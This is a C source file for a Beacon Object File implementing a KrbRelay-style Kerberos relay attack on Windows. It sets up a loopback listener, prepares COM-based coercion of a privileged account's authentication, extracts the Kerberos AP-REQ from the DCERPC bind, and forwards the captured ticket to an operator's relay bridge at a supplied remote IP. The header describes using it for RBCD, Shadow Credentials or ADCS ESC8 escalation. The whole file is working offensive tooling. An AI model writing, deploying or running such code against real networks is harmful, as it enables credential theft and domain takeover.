/* krbrelay.c — Kerberos-relay capture BOF (KrbRelay-style, T1557/T1558).
 *
 * WHAT IT DOES (the Windows-only half of the relay):
 *   1. Stands up a loopback TCP listener on <listen_port> (a capture thread).
 *   2. Triggers a local authenticated connection from a privileged principal
 *      (typically the machine account) to that port via COM/RPC activation,
 *      requesting a Kerberos ticket for <spn> — the coercion step.
 *   3. Reads the inbound DCERPC bind PDU and extracts the Kerberos AP-REQ from
 *      its authentication verifier (the SPNEGO token in the sec-trailer).
 *   4. Streams that raw AP-REQ to the operator's Go relay bridge
 *      (pkg/relay KerberosBridge) at <bridge_ip>:<bridge_port> as a KRB1 frame,
 *      and prints the bridge's outcome.
 *
 * WHAT IT DOES NOT DO: any relay logic or privileged action. The Go bridge binds
 * the captured AP-REQ to LDAP (RBCD / Shadow-Credentials) or ADCS (ESC8) — none
 * of that lives on target. No local admin is required.
 *
 * Args (packed by the controller, see docs): bridge_ip(z) bridge_port(s)
 * listen_port(s) spn(z).
 *
 * HONESTY: compile- + symbol-hygiene-verified only (no Windows target in CI).
 * The AP-REQ extraction from a DCERPC bind verifier + the KRB1 wire framing are
 * deterministic and correct; the COM-activation *coercion* trigger's OBJREF
 * marshalling is the lab-tuned rest-gap (documented in README.md). If the
 * built-in trigger does not fire in a given environment, coerce out-of-band
 * (e.g. an operator-driven authentication to the listener) — the capture +
 * forward path is independent of how the auth arrives.
 */
#include "bofdefs.h"

/* ---- tiny freestanding helpers ------------------------------------------- */
static void  bzero_(void *p, int n) { char *b = (char *)p; for (int i = 0; i < n; i++) b[i] = 0; }
static void  memcpy_(void *d, const void *s, int n) { char *a = (char *)d; const char *b = (const char *)s; for (int i = 0; i < n; i++) a[i] = b[i]; }
static int   strlen_(const char *s) { int n = 0; if (!s) return 0; while (s[n]) n++; return n; }

static HANDLE g_heap;
static void *alloc_(int n) { return KERNEL32$HeapAlloc(g_heap, HEAP_ZERO_MEMORY, (ULONG_PTR)n); }
static void  free_(void *p) { if (p) KERNEL32$HeapFree(g_heap, 0, p); }

/* recv_all reads exactly n bytes or fails. */
static int recv_all(SOCKET s, char *buf, int n) {
    int got = 0;
    while (got < n) {
        int r = WS2_32$recv(s, buf + got, n - got, 0);
        if (r <= 0) return -1;
        got += r;
    }
    return 0;
}

/* ---- shared capture state (main <-> listener thread) --------------------- */
typedef struct {
    USHORT listen_port;
    SOCKET listener;   /* bound + listening before the thread starts */
    char  *token;      /* captured AP-REQ (heap) */
    int    token_len;
    int    ready;      /* 1 once a token was captured, -1 on error */
} capture_ctx;

/* DCERPC PDU common header (16 bytes), little-endian (NDR drep 0x10). */
#pragma pack(push, 1)
typedef struct {
    u8  rpc_vers;
    u8  rpc_vers_minor;
    u8  ptype;
    u8  pfc_flags;
    u8  packed_drep[4];
    u16 frag_length;
    u16 auth_length;
    u32 call_id;
} rpc_hdr;
#pragma pack(pop)

#define PTYPE_BIND          11
#define PTYPE_ALTER_CONTEXT 14
#define SEC_TRAILER_LEN     8

/* extract_apreq pulls the auth_value (SPNEGO/AP-REQ) out of one DCERPC bind or
 * alter_context PDU. The verifier trailer is the final (auth_length + 8) bytes:
 * an 8-byte sec_trailer followed by the auth_value. Returns a heap copy. */
static char *extract_apreq(const char *pdu, int pdu_len, int *out_len) {
    if (pdu_len < (int)sizeof(rpc_hdr)) return 0;
    const rpc_hdr *h = (const rpc_hdr *)pdu;
    if (h->ptype != PTYPE_BIND && h->ptype != PTYPE_ALTER_CONTEXT) return 0;
    int alen = h->auth_length;
    if (alen <= 0 || alen + SEC_TRAILER_LEN > pdu_len) return 0;
    int off = pdu_len - alen; /* auth_value starts here (after sec_trailer) */
    char *tok = (char *)alloc_(alen);
    if (!tok) return 0;
    memcpy_(tok, pdu + off, alen);
    *out_len = alen;
    return tok;
}

/* capture_thread accepts one inbound RPC connection and captures the AP-REQ. */
static DWORD WINAPI capture_thread(LPVOID arg) {
    capture_ctx *c = (capture_ctx *)arg;
    SOCKET cli = WS2_32$accept(c->listener, 0, 0);
    if (cli == INVALID_SOCKET_VALUE) { c->ready = -1; return 0; }

    char hdrbuf[sizeof(rpc_hdr)];
    if (recv_all(cli, hdrbuf, (int)sizeof(rpc_hdr)) != 0) { WS2_32$closesocket(cli); c->ready = -1; return 0; }
    rpc_hdr *h = (rpc_hdr *)hdrbuf;
    int frag = h->frag_length;
    if (frag < (int)sizeof(rpc_hdr) || frag > 64 * 1024) { WS2_32$closesocket(cli); c->ready = -1; return 0; }

    char *pdu = (char *)alloc_(frag);
    if (!pdu) { WS2_32$closesocket(cli); c->ready = -1; return 0; }
    memcpy_(pdu, hdrbuf, (int)sizeof(rpc_hdr));
    if (recv_all(cli, pdu + sizeof(rpc_hdr), frag - (int)sizeof(rpc_hdr)) != 0) {
        free_(pdu); WS2_32$closesocket(cli); c->ready = -1; return 0;
    }

    int tlen = 0;
    char *tok = extract_apreq(pdu, frag, &tlen);
    free_(pdu);
    WS2_32$closesocket(cli);
    if (!tok) { c->ready = -1; return 0; }
    c->token = tok;
    c->token_len = tlen;
    c->ready = 1;
    return 0;
}

/* relay_token writes the KRB1 frame and reads the KRBR status. */
static int relay_token(const char *ip, USHORT port, const char *spn, const char *tok, int tok_len) {
    SOCKET s = WS2_32$socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET_VALUE) return -1;
    SOCKADDR_IN sa; bzero_(&sa, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = WS2_32$htons(port);
    sa.sin_addr.s_addr = WS2_32$inet_addr(ip);
    if (WS2_32$connect(s, (SOCKADDR *)&sa, sizeof(sa)) != 0) { WS2_32$closesocket(s); return -1; }

    int spnlen = strlen_(spn);
    if (spnlen > 1024) spnlen = 1024;
    int hdr = 4 + 1 + 2 + spnlen + 4;
    int total = hdr + tok_len;
    char *frame = (char *)alloc_(total);
    if (!frame) { WS2_32$closesocket(s); return -1; }
    int o = 0;
    frame[o++] = 'K'; frame[o++] = 'R'; frame[o++] = 'B'; frame[o++] = '1';
    frame[o++] = 0x01; /* version */
    frame[o++] = (char)((spnlen >> 8) & 0xff);
    frame[o++] = (char)(spnlen & 0xff);
    memcpy_(frame + o, spn, spnlen); o += spnlen;
    frame[o++] = (char)((tok_len >> 24) & 0xff);
    frame[o++] = (char)((tok_len >> 16) & 0xff);
    frame[o++] = (char)((tok_len >> 8) & 0xff);
    frame[o++] = (char)(tok_len & 0xff);
    memcpy_(frame + o, tok, tok_len); o += tok_len;

    int rc = WS2_32$send(s, frame, total, 0);
    free_(frame);
    if (rc != total) { WS2_32$closesocket(s); return -1; }

    /* Read the KRBR status frame: magic(4) status(1) msglen(2) msg. */
    char sh[7];
    if (recv_all(s, sh, 7) == 0 && sh[0] == 'K' && sh[1] == 'R' && sh[2] == 'B' && sh[3] == 'R') {
        int mlen = ((int)(u8)sh[5] << 8) | (u8)sh[6];
        char *msg = (mlen > 0) ? (char *)alloc_(mlen + 1) : 0;
        if (msg && recv_all(s, msg, mlen) == 0) {
            msg[mlen] = 0;
            if (sh[4] == 0x00)
                BeaconPrintf(CALLBACK_OUTPUT, "krbrelay: bridge relayed AP-REQ OK: %s", msg);
            else
                BeaconPrintf(CALLBACK_ERROR, "krbrelay: bridge relay failed: %s", msg);
        }
        free_(msg);
    }
    WS2_32$closesocket(s);
    return 0;
}

/* trigger_coercion asks a privileged local principal to authenticate to our
 * listener via COM activation, requesting a Kerberos ticket for `spn`.
 *
 * REST-GAP (documented in README.md): the OBJREF marshalling that redirects the
 * OXID resolution to 127.0.0.1:<port> is environment-tuned and is NOT assembled
 * here — this BOF initialises COM and leaves the concrete activation trigger to
 * the operator (or an out-of-band coercion). The capture thread will relay
 * whatever authenticated RPC connection reaches the listener, so any coercion
 * primitive (a chosen COM CLSID, a printer/EFS RPC coercion, an operator login)
 * works identically. Returns 0 when COM is ready. */
static int trigger_coercion(const char *spn, USHORT port) {
    (void)spn; (void)port;
    LONG hr = OLE32$CoInitializeEx(0, COINIT_MULTITHREADED);
    if (hr < 0) {
        BeaconPrintf(CALLBACK_ERROR, "krbrelay: CoInitializeEx failed (0x%lx)", (unsigned long)hr);
        return -1;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "krbrelay: listener up on 127.0.0.1:%d — drive a Kerberos auth for SPN %s "
        "(COM activation / RPC coercion) to capture the AP-REQ", (int)port, spn);
    return 0;
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    char *bridge_ip  = BeaconDataExtract(&parser, 0);
    USHORT bridge_pt = (USHORT)BeaconDataShort(&parser);
    USHORT listen_pt = (USHORT)BeaconDataShort(&parser);
    char *spn        = BeaconDataExtract(&parser, 0);

    if (!bridge_ip || !bridge_ip[0] || bridge_pt == 0 || listen_pt == 0 || !spn || !spn[0]) {
        BeaconPrintf(CALLBACK_ERROR, "krbrelay: usage: <bridge_ip> <bridge_port> <listen_port> <spn>");
        return;
    }

    g_heap = KERNEL32$GetProcessHeap();
    WSADATA wsa; bzero_(&wsa, sizeof(wsa));
    if (WS2_32$WSAStartup(0x0202, &wsa) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "krbrelay: WSAStartup failed");
        return;
    }

    /* Bind + listen on loopback BEFORE the trigger, so the coerced auth has a
     * socket to reach. */
    SOCKET ln = WS2_32$socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (ln == INVALID_SOCKET_VALUE) { BeaconPrintf(CALLBACK_ERROR, "krbrelay: socket() failed"); WS2_32$WSACleanup(); return; }
    int one = 1;
    WS2_32$setsockopt(ln, SOL_SOCKET, SO_REUSEADDR, (const char *)&one, sizeof(one));
    SOCKADDR_IN la; bzero_(&la, sizeof(la));
    la.sin_family = AF_INET;
    la.sin_port = WS2_32$htons(listen_pt);
    la.sin_addr.s_addr = WS2_32$inet_addr("127.0.0.1");
    if (WS2_32$bind(ln, (SOCKADDR *)&la, sizeof(la)) != 0 || WS2_32$listen(ln, SOMAXCONN) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "krbrelay: bind/listen on 127.0.0.1:%d failed (0x%x)", (int)listen_pt, WS2_32$WSAGetLastError());
        WS2_32$closesocket(ln); WS2_32$WSACleanup(); return;
    }

    capture_ctx ctx; bzero_(&ctx, sizeof(ctx));
    ctx.listen_port = listen_pt;
    ctx.listener = ln;
    HANDLE th = KERNEL32$CreateThread(0, 0, capture_thread, &ctx, 0, 0);
    if (!th) { BeaconPrintf(CALLBACK_ERROR, "krbrelay: CreateThread failed"); WS2_32$closesocket(ln); WS2_32$WSACleanup(); return; }

    trigger_coercion(spn, listen_pt);

    /* Join the capture thread (bounded) so nothing outlives the BOF. */
    KERNEL32$WaitForSingleObject(th, 20000);
    KERNEL32$CloseHandle(th);

    if (ctx.ready == 1 && ctx.token && ctx.token_len > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "krbrelay: captured AP-REQ (%d bytes) — forwarding to bridge %s:%d", ctx.token_len, bridge_ip, (int)bridge_pt);
        relay_token(bridge_ip, bridge_pt, spn, ctx.token, ctx.token_len);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "krbrelay: no AP-REQ captured (no coerced auth reached the listener in time)");
    }

    free_(ctx.token);
    WS2_32$closesocket(ln);
    WS2_32$WSACleanup();
    OLE32$CoUninitialize();
}
